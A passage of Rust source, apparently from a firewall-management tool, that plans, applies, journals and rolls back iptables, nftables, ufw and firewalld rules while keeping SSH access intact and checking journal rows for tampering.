                    continue; // keep SSH accept
                }
                steps.push(
                    FwStep::new(&["firewall-cmd", &format!("--remove-rich-rule={r}")])
                        .tolerated_not_exist(),
                );
                steps.push(
                    FwStep::new(&[
                        "firewall-cmd",
                        "--permanent",
                        &format!("--remove-rich-rule={r}"),
                    ])
                    .tolerated_not_exist(),
                );
            }
            steps
        }
    }
}

/// Rewrite generated /etc/ddr/* argv paths under the actual root so a
/// sandbox-rooted live apply (test machines) reads the file it wrote.
fn rooted_steps(root: &Path, steps: &[FwStep]) -> Vec<FwStep> {
    if root == Path::new("/") {
        return steps.to_vec();
    }
    let map = |a: &String| -> String {
        match a.strip_prefix("/etc/ddr/") {
            Some(rest) => root
                .join("etc/ddr")
                .join(rest)
                .to_string_lossy()
                .into_owned(),
            None => a.clone(),
        }
    };
    steps
        .iter()
        .map(|st| FwStep {
            argv: st.argv.iter().map(&map).collect(),
            stdin: st.stdin.clone(),
            tolerate_failure: st.tolerate_failure,
            tolerate_not_exist_only: st.tolerate_not_exist_only,
            tolerate_already_enabled_only: st.tolerate_already_enabled_only,
            check_argv: st.check_argv.as_ref().map(|c| c.iter().map(&map).collect()),
            check_first_jump: st.check_first_jump.clone(),
            prune_stale_jumps: st.prune_stale_jumps.clone(),
            remove_all_jumps: st.remove_all_jumps.clone(),
            ufw_delete_ssh_comment: st.ufw_delete_ssh_comment.clone(),
            journal_as: st.journal_as.clone(),
        })
        .collect()
}

/// Does this backend error mean the rule/chain/table was already
/// absent (the only removal failure that is safe to tolerate)?
/// Precise per-backend phrases only (shard-72): generic absence
/// substrings ("no such", "does not exist", "not found") also
/// appear in real backend failures -- a missing shared library,
/// an uninitialised iptables table, a missing interpreter -- and
/// tolerating those fakes a successful removal. The error text
/// carries the argv prefix, which the nft case keys on.
pub fn is_not_exist_error(e: &io::Error) -> bool {
    // A spawn NotFound (binary missing) is NOT "rule absent"
    // (N-27): tolerating it made removal fake-succeed. Its OS
    // message even contains "No such file or directory", so the
    // kind check must refuse before the text needles run.
    if e.kind() == io::ErrorKind::NotFound {
        return false;
    }
    let m = e.to_string().to_ascii_lowercase();
    // Real backend failures that must surface even though their
    // text contains an absence phrase.
    if [
        "error while loading shared libraries",
        "cannot open shared object",
        "can't initialize iptables table",
        "cannot initialize iptables table",
        "operation not permitted",
        "permission denied",
        "you must be root",
        "firewalld is not running",
        "couldn't load match",
    ]
    .iter()
    .any(|needle| m.contains(needle))
    {
        return false;
    }
    // iptables/ip6tables: deleting an absent rule or chain, and
    // deleting the INPUT jump when the ABOX chain itself is gone
    // ("Couldn't load target `ABOX'"). A couldn't-load for any
    // other target is a missing module and stays an error.
    if m.contains("bad rule (does a matching rule exist")
        || m.contains("no chain/target/match by that name")
        || m.contains("couldn't load target `abox'")
        || m.contains("couldn't load target 'abox'")
        || m.contains("chain 'abox' does not exist")
        || m.contains("chain abox does not exist")
    {
        return true;
    }
    // nft: only our own table delete; its absent-table error is
    // the bare ENOENT text, so key on the argv in the prefix.
    if m.starts_with("nft delete table inet abox") && m.contains("no such file or directory") {
        return true;
    }
    // ufw / firewalld absent-rule errors.
    m.contains("could not delete non-existent rule")
        || m.contains("could not delete nonexistent rule")
        || m.contains("could not delete non existent rule")
        || m.contains("not_enabled")
}

/// DS2-04: a rollback failure must surface with the original
/// error, never `let _` -- a half-rolled-back registry with
/// the journal kept is exactly what the caller must know.
fn err_with_rollback(e: io::Error, rb: io::Result<()>) -> io::Error {
    match rb {
        Ok(()) => e,
        Err(rb_e) => io::Error::new(
            e.kind(),
            format!("{e}; rollback ALSO failed (journal kept for recover): {rb_e}"),
        ),
    }
}

pub fn is_already_enabled_error(e: &io::Error) -> bool {
    let m = e.to_string().to_ascii_lowercase();
    m.contains("already_enabled") || m.contains("already enabled")
}

fn run_steps(exec: &mut dyn Executor, steps: &[FwStep], what: &str) -> io::Result<()> {
    for (i, step) in steps.iter().enumerate() {
        // b20 runtime-numbered steps (iptables stale-jump prune,
        // ufw SSH-copy retirement): argv is the probe shape.
        let special = if let Some(bin) = &step.remove_all_jumps {
            Some(remove_all_abox_jumps(exec, bin))
        } else if let Some(bin) = &step.prune_stale_jumps {
            Some(prune_stale_abox_jumps(exec, bin))
        } else if let Some((port, comment)) = &step.ufw_delete_ssh_comment {
            Some(ufw_delete_ssh_comment(exec, *port, comment))
        } else {
            None
        };
        if let Some(r) = special {
            if let Err(e) = r {
                return Err(io::Error::other(format!(
                    "live {what} failed at step {}/{} ({}): {e}; \
                     files persisted, partial live state possible (rc5)",
                    i + 1,
                    steps.len(),
                    step.argv.join(" ")
                )));
            }
            continue;
        }
        if let Some(bin) = &step.check_first_jump {
            if let Ok((true, out)) = exec.run_status(&[bin, "-S", "INPUT"], b"") {
                let first = out
                    .lines()
                    .find(|l| l.starts_with("-A INPUT"))
                    .map(str::trim);
                if first == Some("-A INPUT -j ABOX") {
                    continue; // jump already first: position proven
                }
            }
        }
        if let Some(check) = &step.check_argv {
            let refs: Vec<&str> = check.iter().map(String::as_str).collect();
            if let Ok((true, _)) = exec.run_status(&refs, b"") {
                continue; // already in place
            }
        }
        let refs: Vec<&str> = step.argv.iter().map(String::as_str).collect();
        let stdin = step.stdin.as_deref().unwrap_or("").as_bytes();
        if let Err(e) = exec.run_stdin(&refs, stdin) {
            if step.tolerate_failure
                && (!step.tolerate_not_exist_only || is_not_exist_error(&e))
                && (!step.tolerate_already_enabled_only || is_already_enabled_error(&e))
            {
                continue;
            }
            return Err(io::Error::other(format!(
                "live {what} failed at step {}/{} ({}): {e}; \
                 files persisted, partial live state possible (rc5)",
                i + 1,
                steps.len(),
                step.argv.join(" ")
            )));
        }
    }
    Ok(())
}

/// Host IPv6 present? /proc/net/if_inet6 non-empty (root-aware so
/// sandbox roots without proc read as no-IPv6).
/// b20 fail-closed: on the real root any read error counts as
/// "IPv6 present" -- the old unwrap_or(false) silently dropped
/// every ip6tables step (fail-open) when /proc was masked or
/// unreadable while v6 was actually in use. Keeping the steps
/// surfaces an apply error instead of opening a hole. Sandbox
/// roots keep NotFound = no-IPv6 (test semantics); other
/// sandbox read errors also fail closed.
pub fn ipv6_enabled(root: &Path) -> bool {
    let prod = root == Path::new("/");
    let path = if prod {
        Path::new("/proc/net/if_inet6").to_path_buf()
    } else {
        root.join("proc/net/if_inet6")
    };
    ipv6_enabled_at(&path, prod)
}

fn ipv6_enabled_at(path: &Path, prod_root: bool) -> bool {
    match crate::safe_open::read_capped_string(path, crate::safe_open::CAP_CONFIG_BYTES) {
        Ok(t) => !t.trim().is_empty(),
        Err(e) => prod_root || e.kind() != io::ErrorKind::NotFound,
    }
}

/// Drop ip6tables steps when they cannot matter: no v6 allowed
/// sources and no IPv6 on the host (ip6tables may not even be
/// installed, e.g. Alpine — running it failed the whole apply).
/// With v6 sources, or IPv6 present (v6 drop still needed), the
/// steps stay.
fn gate_ip6_steps(root: &Path, spec: &FwSpec, steps: Vec<FwStep>) -> Vec<FwStep> {
    if !spec.v6_sources().is_empty() || ipv6_enabled(root) {
        return steps;
    }
    steps
        .into_iter()
        .filter(|st| {
            // L6: bin position only -- a comment/argument merely
            // containing the string must not drop a v4 step.
            !st.argv
                .first()
                .is_some_and(|a| a.contains("ip6tables") || a == "ip6tables-restore")
        })
        .collect()
}

/// Pending-cleanup journal (shard-72): deletion steps an apply
/// owes (backend-switch removal, revoked/cleared/legacy cleanup)
/// are persisted as registry rows BEFORE live-apply and cleared
/// only after every live step succeeds. Without this, a failed
/// cleanup was unrecoverable: the new registry no longer named
/// the revoked source or old backend, so a retry never rebuilt
/// the deletion and the stale allow/drop survived forever.
/// Both phases replay after the new plan (b21-3): deletions
/// that conflict with the merged desired state are dropped
/// first (pending_conflicts_with_desired), so nothing replayed
/// can remove a just-installed restriction, and a plan failure
/// leaves the old restrictions standing instead of an open
/// window. Phase "pre" is the old-backend teardown.
fn is_pending_row(row: &str) -> bool {
    row.starts_with("pending-pre|") || row.starts_with("pending-post|")
}

fn pending_row(phase: &str, step: &FwStep) -> Option<String> {
    let argv = step.journal_as.as_ref().unwrap_or(&step.argv);
    if argv.iter().any(|a| a.contains('|') || a.contains('\n')) {
        return None;
    }
    Some(format!("pending-{phase}|{}", argv.join("|")))
}

/// Structural parse of a firewalld rich rule in the exact
/// generated template:
/// `rule priority="P" family="F" [source address="S"] port
/// port="N" protocol="tcp|udp" accept|drop`.
/// Returns (priority, family, source, port, protocol, action).
/// (priority, family, source, port, protocol, action)
type RichRule<'a> = (&'a str, &'a str, Option<&'a str>, u16, &'a str, &'a str);

fn parse_firewalld_rich_rule(rule: &str) -> Option<RichRule<'_>> {
    let t: Vec<&str> = rule.split_whitespace().collect();
    fn quoted<'a>(tok: &'a str, key: &str) -> Option<&'a str> {
        tok.strip_prefix(key)?
            .strip_prefix('=')?
            .strip_prefix('"')?
            .strip_suffix('"')
    }
    let (prio_t, fam_t, source, port_t, proto_t, action) = match t.as_slice() {
        ["rule", prio, fam, "source", addr, "port", port, proto, action] => (
            *prio,
            *fam,
            Some(quoted(addr, "address")?),
            *port,
            *proto,
            *action,
        ),
        ["rule", prio, fam, "port", port, proto, action] => {
            (*prio, *fam, None, *port, *proto, *action)
        }
        _ => return None,
    };
    let port: u16 = quoted(port_t, "port")?.parse().ok()?;
    if port == 0 {
        return None;
    }
    Some((
        quoted(prio_t, "priority")?,
        quoted(fam_t, "family")?,
        source,
        port,
        quoted(proto_t, "protocol")?,
        action,
    ))
}

/// Only the exact cleanup argv shapes this module generates may
/// replay from the journal; a planted row naming anything else
/// is dropped, never executed.
fn valid_pending_argv(argv: &[String]) -> bool {
    let a: Vec<&str> = argv.iter().map(String::as_str).collect();
    match a.as_slice() {
        [bin, "-D", "INPUT", "-j", "ABOX"] | [bin, "-F", "ABOX"] | [bin, "-X", "ABOX"] => matches!(
            *bin,
            "iptables"
                | "ip6tables"
                | "iptables-legacy"
                | "ip6tables-legacy"
                | "iptables-nft"
                | "ip6tables-nft"
        ),
        ["nft", "delete", "table", "inet", "abox"] => true,
        // SSH-allow revoke (DS2): expanded by pending_steps;
        // conflict-checked against desired ssh_ports so a
        // replay can never delete a still-wanted SSH allow.
        ["abox-ssh-revoke", backend, port] => {
            matches!(*backend, "ufw" | "firewalld") && port.parse::<u16>().is_ok_and(|n| n > 0)
        }
        // Exact generated shapes only (b21-5): allow deletes
        // always name a concrete validated source, deny deletes
        // always `from any`. A planted `allow from any` (which
        // would delete an SSH/admin allow) never replays.
        ["ufw", "--force", "delete", action, "proto", proto, "from", src, "to", "any", "port", port] => {
            matches!(*proto, "tcp" | "udp")
                && port.parse::<u16>().is_ok_and(|n| n > 0)
                && match *action {
                    "allow" => validate_source(src).is_ok(),
                    "deny" => *src == "any",
                    _ => false,
                }
        }
        // Exact generated rich-rule templates only (b21-6):
        // source accept at -50, drop at -40 (current) or 100
        // (legacy). Never the SSH accept (priority -100), never
        // an arbitrary admin rich rule.
        ["firewall-cmd", arg] | ["firewall-cmd", "--permanent", arg] => {
            let Some(rule) = arg.strip_prefix("--remove-rich-rule=") else {
                return false;
            };
            match parse_firewalld_rich_rule(rule) {
                Some((prio, family, source, _port, proto, action)) => {
                    matches!(proto, "tcp" | "udp")
                        && match (prio, action, source) {
                            ("-50", "accept", Some(src)) => {
                                validate_source(src).is_ok()
                                    && family == if src.contains(':') { "ipv6" } else { "ipv4" }
                            }
                            ("-40" | "100", "drop", None) => {
                                matches!(family, "ipv4" | "ipv6")
                            }
                            _ => false,
                        }
                }
                None => false,
            }
        }
        _ => false,
    }
}

/// M14: pending rows that do not parse as a valid generated
/// step are retained verbatim (never silently cleared by a
/// registry rewrite) so the obligation stays visible.
fn invalid_pending_rows(rows: &[String]) -> Vec<String> {
    rows.iter()
        .filter(|r| {
            is_pending_row(r) && {
                let rest = r.split_once('|').map(|(_, v)| v).unwrap_or("");
                let argv: Vec<String> = rest.split('|').map(str::to_string).collect();
                !valid_pending_argv(&argv)
            }
        })
        .cloned()
        .collect()
}

fn pending_steps(rows: &[String], phase: &str) -> Vec<FwStep> {
    let prefix = format!("pending-{phase}|");
    let mut out = Vec::new();
    for argv in rows
        .iter()
        .filter_map(|r| r.strip_prefix(&prefix))
        .map(|rest| rest.split('|').map(str::to_string).collect::<Vec<_>>())
        .filter(|argv| valid_pending_argv(argv))
    {
        if argv.first().map(String::as_str) == Some("abox-ssh-revoke") {
            let port: u16 = argv[2].parse().unwrap_or(0);
            out.extend(ssh_revoke_steps(&argv[1], port));
        } else {
            out.push(
                FwStep::new(&argv.iter().map(String::as_str).collect::<Vec<_>>())
                    .tolerated_not_exist(),
            );
        }
    }
    out
}

/// Real steps revoking one old SSH port's allow, each
/// journalled as the single abox-ssh-revoke row.
fn ssh_revoke_steps(backend: &str, port: u16) -> Vec<FwStep> {
    let journal = vec![
        "abox-ssh-revoke".to_string(),
        backend.to_string(),
        port.to_string(),
    ];
    let mut steps = Vec::new();
    match backend {
        "ufw" => {
            for comment in ["abox-ssh", "abox-ssh-final"] {
                let mut step = FwStep::new(&["ufw", "status", "numbered"]);
                step.ufw_delete_ssh_comment = Some((port, comment.into()));
                step.journal_as = Some(journal.clone());
                steps.push(step);
            }
        }
        "firewalld" => {
            for family in ["ipv4", "ipv6"] {
                let rule = format!(
                    "rule priority=\"-100\" family=\"{family}\" port port=\"{port}\" protocol=\"tcp\" accept"
                );
                for argv in [
                    vec![
                        "firewall-cmd".to_string(),
                        format!("--remove-rich-rule={rule}"),
                    ],
                    vec![
                        "firewall-cmd".to_string(),
                        "--permanent".to_string(),
                        format!("--remove-rich-rule={rule}"),
                    ],
                ] {
                    let mut step =
                        FwStep::new(&argv.iter().map(String::as_str).collect::<Vec<_>>())
                            .tolerated_not_exist();
                    step.journal_as = Some(journal.clone());
                    steps.push(step);
                }
            }
        }
        _ => {}
    }
    steps
}

/// Backend identity a journal step acts on, iptables variant
/// included (b21-4): legacy and nft are different rule stores,
/// so a legacy teardown obligation is NOT discharged by an
/// apply that re-adopts the nft variant (or vice versa).
fn pending_step_family(step: &FwStep) -> Option<&'static str> {
    match step.argv.first().map(String::as_str) {
        Some("nft") => Some("nftables"),
        Some("ufw") => Some("ufw"),
        Some("firewall-cmd") => Some("firewalld"),
        Some("iptables-legacy" | "ip6tables-legacy") => Some("iptables-legacy"),
        Some("iptables-nft" | "ip6tables-nft") => Some("iptables-nft"),
        Some("iptables" | "ip6tables") => Some("iptables"),
        _ => None,
    }
}

fn backend_family(backend: FwBackend) -> &'static str {
    backend.name()
}

/// Does this journal step act on the backend the current
/// operation re-adopts (so replaying it would tear down the
/// fresh rules and it must be discharged instead)? Exact
/// variant identity, except the unknown iptables variant: its
/// bin may alias either store, so a teardown naming it (or
/// named against it) cannot be proven to target only the old
/// store -- discharging may orphan the old chain (fail-closed)
/// while replaying could delete the fresh one (fail-open).
fn pending_family_matches_backend(step: &FwStep, backend: FwBackend) -> bool {
    let Some(fam) = pending_step_family(step) else {
        return false;
    };
    let cur = backend_family(backend);
    if fam == cur {
        return true;
    }
    let iptablesish = |f: &str| f.starts_with("iptables");
    iptablesish(fam) && iptablesish(cur) && (fam == "iptables" || cur == "iptables")
}

/// Does replaying this journal deletion destroy a restriction
/// the desired spec still wants (b21-2/b21-3)? A pending deny/
/// drop delete for a still-restricted port, an allow/accept
/// delete for a still-kept source, or a same-backend chain/
/// table teardown while restrictions remain must be dropped,
/// not replayed: the plan/retained set is the desired state,
/// and replaying first left an open window when the re-assert
/// then failed (ufw) or never ran (partial remove).
fn pending_conflicts_with_desired(step: &FwStep, backend: FwBackend, desired: &FwSpec) -> bool {
    if let Some(j) = &step.journal_as {
        if j.first().map(String::as_str) == Some("abox-ssh-revoke") {
            return j
                .get(2)
                .and_then(|p| p.parse::<u16>().ok())
                .is_some_and(|p| desired.ssh_ports.contains(&p));
        }
    }
    let a: Vec<&str> = step.argv.iter().map(String::as_str).collect();
    match a.as_slice() {
        ["ufw", "--force", "delete", action, "proto", _proto, "from", src, "to", "any", "port", port] =>
        {
            if backend != FwBackend::Ufw {
                return false;
            }
            let Ok(port) = port.parse::<u16>() else {
                return false;
            };
            match *action {
                "deny" => desired.restricted_ports().contains(&port),
                "allow" => desired
                    .sources_for(port)
                    .iter()
                    .any(|s| canonical_source(src).is_ok_and(|c| &c == s)),
                _ => false,
            }
        }
        ["firewall-cmd", arg] | ["firewall-cmd", "--permanent", arg] => {
            if backend != FwBackend::Firewalld {
                return false;
            }
            let Some(rule) = arg.strip_prefix("--remove-rich-rule=") else {
                return false;
            };
            match parse_firewalld_rich_rule(rule) {
                Some((_prio, _fam, source, port, _proto, action)) => match action {
                    "drop" => desired.restricted_ports().contains(&port),
                    "accept" => source.is_some_and(|src| {
                        desired
                            .sources_for(port)
                            .iter()
                            .any(|s| canonical_source(src).is_ok_and(|c| &c == s))
                    }),
                    _ => false,
                },
                None => false,
            }
        }
        // Chain/table teardown (iptables ABOX, nft inet abox).
        _ => desired.restricted() && pending_family_matches_backend(step, backend),
    }
}

/// Persist generated files + registry in one tx, then live-apply.
/// Err after commit = partial (caller rc5); SSH-first ordering in
/// every backend means a mid-apply failure cannot lock out SSH.
/// Persist generated files + registry in one tx, then live-apply.
/// Err after commit = partial (caller rc5); SSH-first ordering in
/// every backend means a mid-apply failure cannot lock out SSH.
///
/// Registry merge (N-02): the new spec replaces the source list
/// for ITS ports only; restrictions on other ports and allowPort
/// rows survive. Revoked sources (same port, old list) are removed
/// from ufw/firewalld after the new rules land; iptables/nft
/// flush-replace the whole merged set. A backend switch removes
/// the old backend's specified-IP rules only AFTER the new
/// backend's rules (SSH accept included) have landed, so a
/// failed switch cannot lock out SSH (shard-72). Cleanup
/// obligations are journalled in the registry (pending-* rows)
/// until every live step succeeds, so a failed cleanup replays
/// on retry instead of being forgotten.
pub fn apply_firewall_live(
    root: &Path,
    backend: FwBackend,
    spec: &FwSpec,
    exec: &mut dyn Executor,
) -> io::Result<Vec<String>> {
    // v230 C3: recover crashed journals before reading state.
    crate::tx::recover(root)?;
    let existing = read_registry_text(root)?.unwrap_or_default();
    let old = parse_registry(&existing);
    let mut merged_map = old.port_sources.clone();
    for (port, sources) in &spec.port_sources {
        if sources.is_empty() {
            merged_map.remove(port);
        } else {
            merged_map.insert(*port, sources.clone());
        }
    }
    let merged = FwSpec::from_port_sources(&merged_map, &spec.ssh_ports)?;
    let plan = generate(backend, &merged);

    // Journal replay from a previous failed apply. A pending
    // teardown aimed at the backend this apply re-adopts (switch
    // back, same iptables variant) is discharged, not executed
    // against the fresh rules; a different variant's teardown
    // is still owed (b21-4). Pending post-cleanup that would
    // delete a restriction the merged spec still wants is
    // dropped outright (b21-3): replaying it before the plan
    // opened the port, and a plan failure before the deny/drop
    // re-landed left it open behind a restricted registry.
    let pending_post_old: Vec<FwStep> = pending_steps(&old.other_rows, "post")
        .into_iter()
        .filter(|st| !pending_conflicts_with_desired(st, backend, &merged))
        .collect();
    let pending_pre_old: Vec<FwStep> = pending_steps(&old.other_rows, "pre")
        .into_iter()
        .filter(|st| !pending_family_matches_backend(st, backend))
        .collect();
    let mut kept_other: Vec<String> = old
        .other_rows
        .iter()
        .filter(|r| !is_pending_row(r))
        .cloned()
        .collect();
    kept_other.extend(invalid_pending_rows(&old.other_rows));
    // old.port_sources were owned by the OLD backend only:
    // same-backend reconciliation may delete matching rules, a
    // switch must not delete pre-existing user rules in the
    // target backend that merely match (shard-72). Legacy-drop
    // cleanup additionally runs on a first-ever firewalld apply
    // (no recorded backend: pre-registry A-Box rules).
    let same_backend = old.backend == Some(backend);

    // Reconciliation steps.
    let mut pre_steps: Vec<FwStep> = Vec::new();
    let mut post_steps: Vec<FwStep> = Vec::new();
    if let Some(old_backend) = old.backend {
        if old_backend != backend && !old.port_sources.is_empty() {
            let old_spec = FwSpec::from_port_sources(&old.port_sources, &spec.ssh_ports)?;
            pre_steps.extend(generate_remove(old_backend, &old_spec));
            if old_backend == FwBackend::Firewalld {
                pre_steps.extend(firewalld_legacy_drop_removes(&old_spec));
            }
        }
    }
    if backend == FwBackend::Firewalld && (same_backend || old.backend.is_none()) {
        // Revoke sources dropped from re-applied ports + legacy
        // priority=100 drops (now superseded by -40).
        let mut revoked_map: std::collections::BTreeMap<u16, Vec<String>> =
            std::collections::BTreeMap::new();
        for (port, _) in &spec.port_sources {
            if let Some(old_sources) = old.port_sources.get(port) {
                let kept = merged.sources_for(*port);
                let revoked: Vec<String> = old_sources
                    .iter()
                    .filter(|s| !canonical_source(s).is_ok_and(|c| kept.contains(&c)))
                    .cloned()
                    .collect();
                if !revoked.is_empty() {
                    revoked_map.insert(*port, revoked);
                }
            }
        }
        if !revoked_map.is_empty() {
            let revoked = FwSpec::from_port_sources(&revoked_map, &spec.ssh_ports)?;
            // Only the accept rules: generate_remove would also
            // drop the (still wanted) -40 drop for the port.
            for r in firewalld_rich_rules(&revoked) {
                if !r.contains(" accept") || r.contains("priority=\"-100\"") {
                    continue;
                }
                post_steps.push(
                    FwStep::new(&["firewall-cmd", &format!("--remove-rich-rule={r}")])
                        .tolerated_not_exist(),
                );
                post_steps.push(
                    FwStep::new(&[
                        "firewall-cmd",
                        "--permanent",
                        &format!("--remove-rich-rule={r}"),
                    ])
                    .tolerated_not_exist(),
                );
            }
        }
        // Ports cleared by this apply (empty sources): their -40
        // drop (and legacy +100) must go too, or the port stays
        // blocked with no registry row to remove it by.
        let cleared_map: std::collections::BTreeMap<u16, Vec<String>> = spec
            .port_sources
            .iter()
            .filter(|(port, sources)| sources.is_empty() && old.port_sources.contains_key(port))
            .filter_map(|(port, _)| old.port_sources.get(port).map(|s| (*port, s.clone())))
            .collect();
        if !cleared_map.is_empty() {
            let cleared = FwSpec::from_port_sources(&cleared_map, &spec.ssh_ports)?;
            for r in firewalld_rich_rules(&cleared) {
                if !r.contains(" drop") {
                    continue;
                }
                post_steps.push(
                    FwStep::new(&["firewall-cmd", &format!("--remove-rich-rule={r}")])
                        .tolerated_not_exist(),
                );
                post_steps.push(
                    FwStep::new(&[
                        "firewall-cmd",
                        "--permanent",
                        &format!("--remove-rich-rule={r}"),
                    ])
                    .tolerated_not_exist(),
                );
            }
            post_steps.extend(firewalld_legacy_drop_removes(&cleared));
        }
        post_steps.extend(firewalld_legacy_drop_removes(&merged));
    }
    if backend == FwBackend::Ufw && same_backend {
        // Revoke old allows for re-applied ports (deny stays: the
        // merged plan re-prepends it ahead of everything).
        for (port, _) in &spec.port_sources {
            if let Some(old_sources) = old.port_sources.get(port) {
                let kept = merged.sources_for(*port);
                for s in old_sources
                    .iter()
                    .filter(|s| !canonical_source(s).is_ok_and(|c| kept.contains(&c)))
                {
                    for proto in ["tcp", "udp"] {
                        post_steps.push(
                            FwStep::new(&[
                                "ufw",
                                "--force",
                                "delete",
                                "allow",
                                "proto",
                                proto,
                                "from",
                                s,
                                "to",
                                "any",
                                "port",
                                &port.to_string(),
                            ])
                            .tolerated_not_exist(),
                        );
                    }
                }
                if kept.is_empty() {
                    for proto in ["tcp", "udp"] {
                        post_steps.push(
                            FwStep::new(&[
                                "ufw",
                                "--force",
                                "delete",
                                "deny",
                                "proto",
                                proto,
                                "from",
                                "any",
                                "to",
                                "any",
                                "port",
                                &port.to_string(),
                            ])
                            .tolerated_not_exist(),
                        );
                    }
                }
            }
        }
    }

    // DS2 suspicion 3: SSH port changed since the recorded
    // apply -- revoke the old port's SSH allow (new allow is
    // already in the plan, applied first; these are post
    // steps). Only same-backend: a switch's old-backend
    // teardown above owns its rules, and ufw/firewalld SSH
    // allows are otherwise deliberately kept.
    if same_backend {
        for old_port in old.ssh_ports.iter().filter(|p| !spec.ssh_ports.contains(p)) {
            post_steps.extend(ssh_revoke_steps(backend.name(), *old_port));
        }
    }

    // Persist every cleanup obligation (replayed + new) with the
    // registry; cleared below only after all live steps succeed.
    let mut journal_rows: Vec<String> = Vec::new();
    for (phase, steps) in [
        ("post", &pending_post_old),
        ("post", &post_steps),
        ("pre", &pending_pre_old),
        ("pre", &pre_steps),
    ] {
        for st in steps {
            if let Some(row) = pending_row(phase, st) {
                if !journal_rows.contains(&row) {
                    journal_rows.push(row);
                }
            }
        }
    }
    let journal_other: Vec<String> = kept_other
        .iter()
        .cloned()
        .chain(journal_rows.iter().cloned())
        .collect();

    let mut tx = Tx::begin(root)?;
    let mut changed = Vec::new();
    let r = (|| -> io::Result<()> {
        for (rel, content) in &plan.files {
            tx.write(rel, content.as_bytes(), 0o600)?;
            changed.push(rel.clone());
        }
        // Legacy location etc/ddr/.tx/fw/* (pre-N2): delete so a
        // stale copy cannot be mistaken for the live ruleset.
        for (rel, _) in &plan.files {
            if let Some(name) = rel.strip_prefix("etc/ddr/fw/") {
                tx.delete(&format!("etc/ddr/.tx/fw/{name}"))?;
            }
        }
        tx.write(
            REGISTRY_REL,
            registry_text_rows(plan.backend, &merged, &old.allow_rows, &journal_other).as_bytes(),
            0o600,
        )?;
        changed.push(REGISTRY_REL.into());
        Ok(())
    })();
    match r {
        Ok(()) => tx.commit()?,
        Err(e) => {
            return Err(err_with_rollback(e, tx.rollback()));
        }
    }
    // Order: new plan first (SSH first), then old-backend
    // teardown (new + replayed), replayed post-cleanup, new
    // post-cleanup. Replayed deletions run only once the
    // desired restrictions have landed (b21-3).
    let mut steps: Vec<FwStep> = plan.steps.to_vec();
    steps.extend(pre_steps);
    steps.extend(pending_pre_old);
    steps.extend(pending_post_old);
    steps.extend(post_steps);
    let rooted = rooted_steps(root, &steps);
    let steps = gate_ip6_steps(root, &merged, rooted.clone());
    // M14: journal obligations the ip6 gate dropped were NOT
    // discharged; their rows survive the clear below.
    let gated_out: Vec<Vec<String>> = rooted
        .iter()
        .filter(|st| !steps.iter().any(|s| s.argv == st.argv))
        .map(|st| st.journal_as.clone().unwrap_or_else(|| st.argv.clone()))
        .collect();
    run_steps(exec, &steps, "firewall apply")?;
    if !journal_rows.is_empty() {
        let mut final_other = kept_other.clone();
        for row in &journal_rows {
            let argv: Vec<String> = row
                .split_once('|')
                .map(|(_, v)| v.split('|').map(str::to_string).collect())
                .unwrap_or_default();
            if gated_out.contains(&argv) && !final_other.contains(row) {
                final_other.push(row.clone());
            }
        }
        // All cleanup landed: clear the journal. A failure here
        // leaves the rows for an idempotent replay on retry.
        let mut tx = Tx::begin(root)?;
        let r = tx.write(
            REGISTRY_REL,
            registry_text_rows(plan.backend, &merged, &old.allow_rows, &final_other).as_bytes(),
            0o600,
        );
        match r {
            Ok(()) => tx.commit()?,
            Err(e) => {
                return Err(err_with_rollback(e, tx.rollback()));
            }
        }
    }
    Ok(changed)
}

/// Live-remove first (files stay for retry on failure), then
/// persist the retained state. The registry is the truth (N-02):
/// the removed set is restored from registry rows, so a wrong
/// caller --ports/--allow cannot leave orphans; removing one port
/// retains restrictions on the others (re-applied for the
/// flush-style backends) and allowPort rows always survive.
/// Empty caller ports = remove every registered restriction.
pub fn remove_firewall_live(
    root: &Path,
    backend: FwBackend,
    spec: &FwSpec,
    exec: &mut dyn Executor,
) -> io::Result<Vec<String>> {
    // v230 C3: recover crashed journals before reading state.
    crate::tx::recover(root)?;
    let existing = read_registry_text(root)?.unwrap_or_default();
    let reg = parse_registry(&existing);
    let backend = reg.backend.unwrap_or(backend);
    let (removed, retained) = if reg.port_sources.is_empty() {
        (
            spec.clone(),
            FwSpec::from_port_sources(&Default::default(), &spec.ssh_ports)?,
        )
    } else {
        let target: Vec<u16> = if spec.proxy_ports.is_empty() {
            reg.port_sources.keys().copied().collect()
        } else {
            spec.proxy_ports
                .iter()
                .copied()
                .filter(|p| reg.port_sources.contains_key(p))
                .collect()
        };
        let removed_map: std::collections::BTreeMap<u16, Vec<String>> = target
            .iter()
            .filter_map(|p| reg.port_sources.get(p).map(|s| (*p, s.clone())))
            .collect();
        let retained_map: std::collections::BTreeMap<u16, Vec<String>> = reg
            .port_sources
            .iter()
            .filter(|(p, _)| !target.contains(p))
            .map(|(p, s)| (*p, s.clone()))
            .collect();
        (
            FwSpec::from_port_sources(&removed_map, &spec.ssh_ports)?,
            FwSpec::from_port_sources(&retained_map, &spec.ssh_ports)?,
        )
    };
    // Journalled cleanup from a failed apply is still owed;
    // replay it after the retained set is re-asserted below,
    // then drop the journal rows from the retained registry.
    // Cleanup that would delete a retained restriction is
    // dropped, not replayed (b21-2): retained ufw rules are
    // not re-asserted below (prepend duplicates), so replaying
    // a retained deny delete silently opened the port behind
    // a restricted registry.
    let mut kept_other: Vec<String> = reg
        .other_rows
        .iter()
        .filter(|r| !is_pending_row(r))
        .cloned()
        .collect();
    kept_other.extend(invalid_pending_rows(&reg.other_rows));
    let pending_replay: Vec<FwStep> = pending_steps(&reg.other_rows, "post")
        .into_iter()
        .chain(pending_steps(&reg.other_rows, "pre"))
        .filter(|st| !pending_conflicts_with_desired(st, backend, &retained))
        .collect();
    let mut steps: Vec<FwStep> = Vec::new();
    steps.extend(generate_remove(backend, &removed));
    if backend == FwBackend::Firewalld {
        steps.extend(firewalld_legacy_drop_removes(&removed));
    }
    // Flush-style backends: removing the chain/table also removed
    // retained restrictions; re-apply them. firewalld likewise
    // re-asserts retained rules (already-enabled tolerated). ufw
    // retained rules were never touched and prepend would
    // duplicate, so its steps are excluded -- but its rules
    // FILE is still regenerated from the retained set (b21-1),
    // or ufw.rules kept naming the removed port.
    let retained_plan = if retained.restricted() {
        let plan = generate(backend, &retained);
        if backend != FwBackend::Ufw {
            steps.extend(plan.steps.iter().cloned());
        }
        Some(plan)
    } else {
        None
    };
    steps.extend(pending_replay.clone());
    let gate_spec = if retained.restricted() {
        &retained
    } else {
        &removed
    };
    let rooted = rooted_steps(root, &steps);
    let steps = gate_ip6_steps(root, gate_spec, rooted.clone());
    let gated_out: Vec<Vec<String>> = rooted
        .iter()
